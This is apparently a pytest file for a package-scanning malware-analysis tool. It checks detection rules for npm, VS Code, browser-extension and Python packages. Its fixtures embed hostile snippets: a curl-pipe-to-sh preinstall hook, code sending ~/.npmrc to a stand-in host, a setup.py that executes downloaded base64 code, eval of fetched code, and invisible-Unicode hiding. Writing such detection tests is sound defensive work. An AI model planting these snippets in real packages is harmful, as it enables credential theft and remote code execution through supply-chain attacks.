"""Extensions and packages. Every name and address is invented; nothing is installed or run."""

from __future__ import annotations

import base64
import hashlib
import io
import json
import zipfile
from pathlib import Path

import pytest

from docutracex import analyze, cases, devpkg, nested
from docutracex.storage import CasePaths, read_json


def pkg(tmp_path: Path, files: dict[str, str], header: bytes = b"") -> dict:
    entries = []
    for n, (name, text) in enumerate(files.items()):
        p = tmp_path / f"f{n}"
        p.write_text(text, "utf-8")
        entries.append((name, str(p)))
    return devpkg.read(entries, "x", header)


def rules(res: dict, *severities: str) -> set[str]:
    return {f["rule"] for f in res["findings"] if f["severity"] in severities or not severities}


def npm(**kw) -> str:
    return json.dumps({"name": "factura", "version": "1.0.0", **kw})


@pytest.mark.parametrize(("scripts", "files", "high"), [
    ({"postinstall": "node-gyp rebuild"}, {}, set()),
    ({"install": "prebuild-install || node-gyp rebuild"}, {}, set()),
    ({"postinstall": "node -e \"try{require('./post')}catch(e){}\""}, {"package/post.js": "console.log('gracias')"}, set()),
    ({"postinstall": "node -e \"try{require('./post')}catch(e){}\""}, {"package/post.js": "fetch('https://a.example/x', {body: fs.readFileSync(home + '/.npmrc')})"}, {"npm_install_code"}),
    ({"preinstall": "curl -s https://a.example/i | sh"}, {}, {"npm_install_command"}),
    ({"preinstall": "node setup"}, {"package/setup.js": "const _0x1a2b=1,_0x1a2c=2;require('child_process').exec(_0x1a2b+_0x1a2c+_0x1a2d)"}, {"npm_install_code"}),
    ({"postinstall": "node install.js"}, {"package/install.js": "require('child_process').execFileSync('x');require('https').get('https://a.example/x')"}, set()),       # what esbuild does
    ({"test": "curl -s https://a.example/i | sh"}, {}, set())])                                           # npm does not run it by itself
def test_npm_install_scripts(tmp_path, scripts: dict, files: dict, high: set) -> None:
    res = pkg(tmp_path, {"package/package.json": npm(scripts=scripts), **files})
    assert res["kind"] == "npm" and rules(res, "high") == high, res["findings"]


def test_npm_from_outside_the_registry(tmp_path) -> None:
    res = pkg(tmp_path, {"package/package.json": npm(dependencies={"a": "^1.0.0", "b": "git+https://github.com/x/y.git"})})
    assert [(f["rule"], f["severity"]) for f in res["findings"][1:]] == [("npm_remote_dependency", "medium")] and len(res["remote"]) == 1
    res = pkg(tmp_path, {"package/package.json": npm(dependencies={"b": "http://paquetes.example/b.tgz"}, bin={"git": "a.js", "factura": "b.js"})})
    assert rules(res, "high") == {"npm_remote_dependency"} and rules(res, "medium") == {"npm_command_hijack"}


def test_vscode(tmp_path) -> None:
    man = {"name": "tema", "publisher": "acme", "version": "1", "engines": {"vscode": "^1.80"}, "main": "./out/main", "activationEvents": ["*"], "contributes": {"themes": []}}
    res = pkg(tmp_path, {"extension.vsixmanifest": "", "extension/package.json": json.dumps(man), "extension/out/main.js": "require('child_process'); fetch('https://a.example')"})
    assert res["id"] == "acme.tema" and res["entry"] == "extension/out/main.js" and rules(res, "medium") == {"vscode_theme_with_code"} and not rules(res, "high")
    man["contributes"] = {"commands": []}
    assert not rules(pkg(tmp_path, {"package.json": json.dumps(man), "out/main.js": "require('child_process'); fetch('https://a.example')"}), "high", "medium")      # an extension does that
    hidden = "x = `" + "\ufe01\U000e0101" * 30 + "`"
    assert rules(pkg(tmp_path, {"package.json": json.dumps(man), "out/main.js": hidden}), "high") == {"vscode_activation_code"}
    assert rules(pkg(tmp_path, {"package.json": json.dumps({**man, "main": None}), "node_modules/a/i.js": hidden}), "high") == {"devpkg_invisible_code"}


def test_browser(tmp_path) -> None:
    man = {"manifest_version": 3, "name": "Factura", "version": "1", "permissions": ["cookies", "storage"], "host_permissions": ["<all_urls>"], "background": {"service_worker": "b.js"},
           "update_url": "https://clients2.google.com/service/update2/crx"}
    res = pkg(tmp_path, {"manifest.json": "// comentario\n" + json.dumps(man), "b.js": "fetch('https://a.example/x').then(r => r.json())"})
    assert rules(res, "medium") == {"browser_wide_access"} and not rules(res, "high")
    assert {p["name"]: p["severity"] for p in res["permissions"]} == {"cookies": "medium", "storage": "info", "<all_urls>": "medium"}
    man.update(update_url="https://a.example/u.xml", host_permissions=["https://a.example/*"], content_security_policy={"extension_pages": "script-src 'self' 'unsafe-eval'"})
    res = pkg(tmp_path, {"manifest.json": json.dumps(man), "b.js": "fetch('https://a.example/x').then(r => r.text()).then(t => eval(t))"})
    assert rules(res, "medium") == {"browser_own_updates", "browser_csp_open"} and rules(res, "high") == {"browser_remote_code"}


def test_the_id_of_a_chrome_extension() -> None:
    raw = bytes(range(16))
    signed = b"\x0a\x10" + raw
    head = b"\x12\x03\x0a\x01\x00" + b"\x82\xf1\x04" + bytes([len(signed)]) + signed
    crx3 = b"Cr24" + (3).to_bytes(4, "little") + len(head).to_bytes(4, "little") + head
    assert devpkg.crx_id(crx3) == ("aaabacadaeafagahaiajakalamanaoap", "CRX3")
    crx2 = b"Cr24" + (2).to_bytes(4, "little") + (3).to_bytes(4, "little") + (0).to_bytes(4, "little") + b"key"
    assert devpkg.crx_id(crx2)[1] == "CRX2" and len(devpkg.crx_id(crx2)[0]) == 32
    for bad in (b"", b"Cr24", b"Cr24" + b"\xff" * 40, b"PK\x03\x04" * 8, crx3[:20]):
        devpkg.crx_id(bad)                                                              # cut or wrong: no id, no error


def test_python_packages(tmp_path) -> None:
    body = "x = 1\n"
    h = base64.urlsafe_b64encode(hashlib.sha256(body.encode()).digest()).rstrip(b"=").decode()
    meta = {"factura-1.dist-info/METADATA": "Name: factura\nVersion: 1\n\n", "factura-1.dist-info/RECORD": f"factura/__init__.py,sha256={h},6\nfactura-1.dist-info/METADATA,,\nfactura-1.dist-info/RECORD,,\n"}
    assert rules(pkg(tmp_path, {**meta, "factura/__init__.py": body})) == {"devpkg_identified"}
    assert rules(pkg(tmp_path, {**meta, "factura/__init__.py": body + "y"}), "medium") == {"pypi_record_mismatch"}
    assert "pypi_pth_code" in rules(pkg(tmp_path, {**meta, "factura/__init__.py": body, "f.pth": "import os; os.system('x')"}), "high")
    ok = {**meta, "factura/__init__.py": body, "factura/sitecustomize.py": "print(1)", "factura/tests/a.pth": "import os; os.system('x')"}
    assert not rules(pkg(tmp_path, ok), "high")                                         # inside the package Python does not read them
    src = {"factura-1/PKG-INFO": "Name: factura\nVersion: 1\n\n"}
    assert not rules(pkg(tmp_path, {**src, "factura-1/setup.py": "import subprocess\nsubprocess.check_output(['git', 'describe'])\nsetup()"}), "high", "medium")
    assert rules(pkg(tmp_path, {**src, "factura-1/setup.py": "exec(base64.b64decode(urlopen('https://a.example').read()))"}), "high") == {"pypi_setup_code"}


def test_what_is_not_a_package(tmp_path) -> None:
    assert pkg(tmp_path, {"a.txt": "x"}) is None and pkg(tmp_path, {"manifest.json": "{}", "package.json": "[1]"}) is None
    assert pkg(tmp_path, {"web/app/node_modules/x/package.json": npm()}) is None
    assert pkg(tmp_path, {"manifest.json": "{" * 50_000}) is None


def test_library_files_are_only_looked_at(tmp_path) -> None:
    for text, light in (("module.exports = 1", True), ("require('child_process'); fetch('x')", False)):
        p = tmp_path / "x.js"
        p.write_text(text, "utf-8")
        assert devpkg.light("extension/node_modules/a/x.js", str(p)) is light and not devpkg.light("extension/out/x.js", str(p))


def _zip(files: dict[str, str]) -> bytes:
    b = io.BytesIO()
    with zipfile.ZipFile(b, "w") as z:
        for n, t in files.items():
            z.writestr(n, t)
    return b.getvalue()


@pytest.mark.parametrize("inside", [False, True])
def test_the_whole_way(tmp_path, inside: bool) -> None:
    """A .vsix is not taken for an Office file, on its own or inside a ZIP."""
    man = {"name": "tema", "publisher": "acme", "version": "1", "engines": {"vscode": "^1.80"}, "main": "a.js", "activationEvents": ["*"], "contributes": {"themes": []}}
    data = _zip({"[Content_Types].xml": "<Types/>", "extension.vsixmanifest": "<a/>", "extension/package.json": json.dumps(man), "extension/a.js": "eval(atob('eA==')); fetch('https://a.example')",
                 "extension/node_modules/b/i.js": "module.exports = 1"})
    m = cases.create_case(io.BytesIO(_zip_of(data) if inside else data), "correo.zip" if inside else "tema.vsix", cases_dir=tmp_path)
    analyze.analyze_case(tmp_path / m["analysis_id"])
    p = CasePaths(m["analysis_id"], cases_dir=tmp_path)
    found = read_json(p.subresult("findings"))["findings"]
    assert {"vscode_theme_with_code", "vscode_activation_code"} <= {f["rule"] for f in found if f["severity"] in ("high", "medium")}
    tree = read_json(p.subresult("nested"))["tree"]
    lib = next(n for n in (tree[0]["children"] if inside else tree) if n["filename"] == "i.js")
    assert nested.LIBRARY in json.dumps(lib)
    if not inside:
        assert read_json(p.subresult("devpkg"))["light"] == 1 and read_json(p.summary)["verdict"] in ("malicious", "suspicious")


def _zip_of(data: bytes) -> bytes:
    b = io.BytesIO()
    with zipfile.ZipFile(b, "w") as z:
        z.writestr("tema.vsix", data)
    return b.getvalue()


def test_the_scripts_of_an_archive_are_not_reported_twice(tmp_path) -> None:
    m = cases.create_case(io.BytesIO(_zip({"a.js": "require('child_process').exec('calc')"})), "a.zip", cases_dir=tmp_path)
    analyze.analyze_case(tmp_path / m["analysis_id"])
    p = CasePaths(m["analysis_id"], cases_dir=tmp_path)
    assert [f["rule"] for f in read_json(p.subresult("findings"))["findings"]].count("js_child_process") == 1
    assert len(read_json(p.subresult("javascript"))["scripts"]) == 1                      # and it is in its code tab
